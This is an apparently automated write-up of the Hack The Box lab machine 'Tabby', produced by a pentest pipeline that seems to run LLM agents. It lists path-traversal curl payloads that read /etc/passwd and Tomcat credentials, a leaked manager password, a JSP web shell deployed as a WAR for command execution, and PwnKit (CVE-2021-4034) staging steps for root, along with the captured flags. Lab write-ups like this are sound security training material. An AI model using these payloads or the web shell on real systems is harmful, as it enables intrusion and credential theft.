# Tabby (HTB machine 259)

- **Difficulty** 48 (Easy), Linux
- **Started** 2026-11-27T14:30:12Z, IP `10.129.138.137`
- **ArTeX task** 141
- **User flag** `8bfdd66bce5d2f374a7d83ac42b3fa91` — accepted
- **Root flag** `120a30083a7cc7374da0a65669461def` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 144 blobs referencing `10.129.138.137`.
- ArTeX task `141`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — CVE-2021-4034 PwnKit — polkit pkexec local privilege escalation to root (finding #286, `local_privilege_escalation`)
  - **high** — Unauthenticated local file inclusion / path traversal in news.php (finding #287, `path_traversal`)
  - **high** — Tomcat manager WAR deployment yields remote code execution (weak/leaked manager credentials) (finding #288, `remote_code_execution`)

## Evidence-backed expansion

### Enumeration

- Host: tabby / 10.129.138.137, Ubuntu 20.04 LTS (Focal Fossa), kernel 5.4.0-31-generic #35-Ubuntu. (finding #286)
- Package: policykit-1 0.105-26ubuntu1 (also libpolkit-agent-1-0, libpolkit-gobject-1-0 at the same version) — the pre-fix build for CVE-2021-4034. (finding #286)
- Binary: /usr/bin/pkexec, -rwsr-xr-x 1 root root 31032 Aug 16 2019, pkexec version 0.105. (finding #286)
- Affected principals: any local user, including tomcat (uid 997) and ash (uid 1000). / is mounted read-only (/dev/sda2 ro) but /tmp and /var/tmp are rw (and not noexec), which is all the exploit needs. (finding #286)
- Same root cause would apply to every other host still running an unpatched polkit 0.105/0.113/0.115/0.118 build; only this host was tested. (finding #286)
- Asset: 10.129.138.137 (host tabby), asset ids 1960 / 1962 / 1973. (finding #287)
- Interface: GET http://10.129.138.137/news.php?file=<path> on port 80 (Apache/2.4.41 (Ubuntu)). (finding #287)
- Vulnerable code: /var/www/html/news.php. (finding #287)
- Downstream exposure made reachable by the leak: Tomcat 9 manager on port 8080 (/manager/text/deploy), which led to RCE as user tomcat (finding 288) and root via CVE-2021-4034 (finding 286). (finding #287)
- Asset: 10.129.138.137 (HTB "Tabby"), Ubuntu 20.04 LTS, kernel 5.4.0-31-generic. (finding #288)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #286 (critical, `local_privilege_escalation`) — CVE-2021-4034 PwnKit — polkit pkexec local privilege escalation to root**
- **Attack path:** /usr/bin/pkexec on the Tabby host (10.129.138.137) is a SUID-root binary from the pre-patch policykit-1 package 0.105-26ubuntu1, vulnerable to CVE-2021-4034 (PwnKit). Any local user — in this case the low-privileged service account tomcat (uid 997) obtained via the Tomcat manager WAR deployment — can execute a crafted argc == 0 invocation of pkexec with an attacker-controlled GCONV_PATH and load a malicious gconv module as uid 0, yielding a full root shell context. This was executed live on the target and used to read both HTB flags.
- **Reproduction / commands:** (1) Confirm the vulnerable precondition: dpkg -l | grep -i policykit mount | grep -E ' /tmp | /var/tmp ' (2) Stage the exploit in /tmp/pwn: mkdir -p /tmp/pwn/GCONV_PATH=. printf 'module UTF-8// PWNKIT// pwnkit 1\n' > gconv-modules cp /bin/true 'GCONV_PATH=./pwnkit.so:.' # upload the compiled payload as /tmp/pwn/pwnkit.so (see PoC) (3) Compile the payload .so and the argc=0 trigger on the attacker box (source in PoC), upload both, chmod +x cve4034. (4) Trigger and read the flags: cd /tmp/pwn && ./cve4034; echo EXIT=$? cat /tmp/root_flag.txt; cat /tmp/user_flag.txt Expected: EXIT=0, then the two flag values printed (files created root:root, mode 666).

**Finding #287 (high, `path_traversal`) — Unauthenticated local file inclusion / path traversal in news.php**
- **Attack path:** http://10.129.138.137/news.php takes the GET parameter file, prepends the string files/ to it and passes the result straight to fopen(). Because ../ sequences are never filtered, any unauthenticated visitor can walk out of the web root and read arbitrary files readable by the Apache user (www-data) — including /etc/passwd and Tomcat's credential store tomcat-users.xml.
- **Reproduction / commands:** (1) Confirm the endpoint behaves normally with a legitimate relative file name (baseline, proves the files/ prefix): curl -s --noproxy '*' 'http://10.129.138.137/news.php?file=statement' → returns the 200 OK news page HTML. (2) Traverse out of the web root to read /etc/passwd: <redacted> -s --noproxy '*' 'http://10.129.138.137/news.php?file=../../../../etc/passwd' → prints the raw passwd file (root first line, ending with ash:x:1000:1000:clive:/home/ash:/bin/bash). (3) Confirm host identity: curl -s --noproxy '*' 'http://10.129.138.137/news.php?file=../../../../etc/hostname' → tabby. (4) Read the application's own source to confirm the sink: curl -s --noproxy '*' 'http://10.129.138.137/news.php?file=../../../../var/www/html/news.php' → returns the PHP source (see Evidence).

**Finding #288 (high, `remote_code_execution`) — Tomcat manager WAR deployment yields remote code execution (weak/leaked manager credentials)**
- **Attack path:** The Tomcat manager application on http://10.129.138.137:8080 is reachable from the network and is protected only by a static, weak password (tomcat:$3cureP4s5w0rd123!, roles admin-gui,manager-script) recovered from the host's own tomcat-users.xml. Using that credential, the manager text API accepted an uploaded WAR whose JSP executes Runtime.exec("/bin/bash","-c",<c>), giving unauthenticated-to-the-host remote code execution as the tomcat service account (uid 997). Credentials were obtained through a separate path traversal in news.php (finding 287 / node 1817); this finding covers the RCE achieved with them.
- **Reproduction / commands:** (1) Confirm the manager endpoint and credential (credential already leaked via the news.php path traversal — see finding 287): curl -s --noproxy '*' -u 'tomcat:$3cureP4s5w0rd123!' \ "http://10.129.138.137:8080/manager/text/list" (2) Build a command-execution WAR — a JSP that runs a bash command supplied in the c parameter: <%@ page import="java.util.*,java.io.*" %><% String c=request.getParameter("c"); if(c!=null){ Process p=Runtime.getRuntime().exec(new String[]{"/bin/bash","-c",c}) … (3) Deploy through the manager text API: curl -s --noproxy '*' -u 'tomcat:$3cureP4s5w0rd123!' -T shell.war \ "http://10.129.138.137:8080/manager/text/deploy?path=/x&update=true" # -> OK - Deployed application at context path [/x] (4) Execute commands: curl -s --noproxy '*' "http://10.129.138.137:8080/x/?c=id" # -> uid=997(tomcat) gid=997(tomcat) groups=997(tomcat) curl -s --noproxy '*' -G "http://10.129.138.137:8080/x/" --data-urlencode "c=ls -la /var/www/html/files"

### Privilege escalation

- **Finding #286 (critical) — CVE-2021-4034 PwnKit — polkit pkexec local privilege escalation to root:** /usr/bin/pkexec on the Tabby host (10.129.138.137) is a SUID-root binary from the pre-patch policykit-1 package 0.105-26ubuntu1, vulnerable to CVE-2021-4034 (PwnKit). Any local user — in this case the low-privileged service account tomcat (uid 997) obtained via the Tomcat manager WAR deployment — can execute a crafted argc == 0 invocation of pkexec with an attacker-controlled GCONV_PATH and load a malicious gconv module as uid 0, yielding a full root shell context. This was …
- **Finding #287 (high) — Unauthenticated local file inclusion / path traversal in news.php:** http://10.129.138.137/news.php takes the GET parameter file, prepends the string files/ to it and passes the result straight to fopen(). Because ../ sequences are never filtered, any unauthenticated visitor can walk out of the web root and read arbitrary files readable by the Apache user (www-data) — including /etc/passwd and Tomcat's credential store tomcat-users.xml.
- **Finding #288 (high) — Tomcat manager WAR deployment yields remote code execution (weak/leaked manager credentials):** The Tomcat manager application on http://10.129.138.137:8080 is reachable from the network and is protected only by a static, weak password (tomcat:$3cureP4s5w0rd123!, roles admin-gui,manager-script) recovered from the host's own tomcat-users.xml. Using that credential, the manager text API accepted an uploaded WAR whose JSP executes Runtime.exec("/bin/bash","-c",<c>), giving unauthenticated-to-the-host remote code execution as the tomcat service account (uid 997). …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 259).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=141` has status `done`, completed `2026-11-27T14:45:28.074305+00:00`.
- Findings recorded for this task: 3 (finding IDs #286, #287, #288).
- Measured impact recorded in finding reports: #286: 1 of 1 executions of the custom static trigger (./cve4034, argc=0 execve of /usr/bin/pkexec) returned EXIT=0 and produced root-context artifacts — no failed variants against the target. Root authored /tmp/flags: -rw-rw-rw- 1 root root 66 (66 bytes = both 32-char flags + … | #287: 8 distinct files successfully read/downloaded out of 10 paths attempted through the file parameter (/etc/passwd, /etc/hostname, /usr/share/tomcat9/etc/tomcat-users.xml, /var/www/html/news.php, /var/www/html/Readme.txt, /var/www/html/index.php …

### Source references

- Queue entry: `notes/queue.json` (id 259, slug `tabby-259`, state `solved`, retired `true`).
- Task record: `data/tasks/141/` (38 files; task name `HTB Tabby (10.129.138.137)`).
- Local ARTEX task DB findings: #286, #287, #288.
- Captured transcripts: `data/transcripts/conv-287.jsonl`, `data/transcripts/conv-288.jsonl`, `data/transcripts/conv-289.jsonl`, `data/transcripts/exp141-planner.jsonl`, `data/transcripts/exp141-worker-i1812.jsonl`, `data/transcripts/exp141-worker-i1819.jsonl`, `data/transcripts/exp141-worker-i1821.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 144 blobs referencing `10.129.138.137`.
- Historical ARTEX run log: `.work/logs/box-259.log` (main checkout).
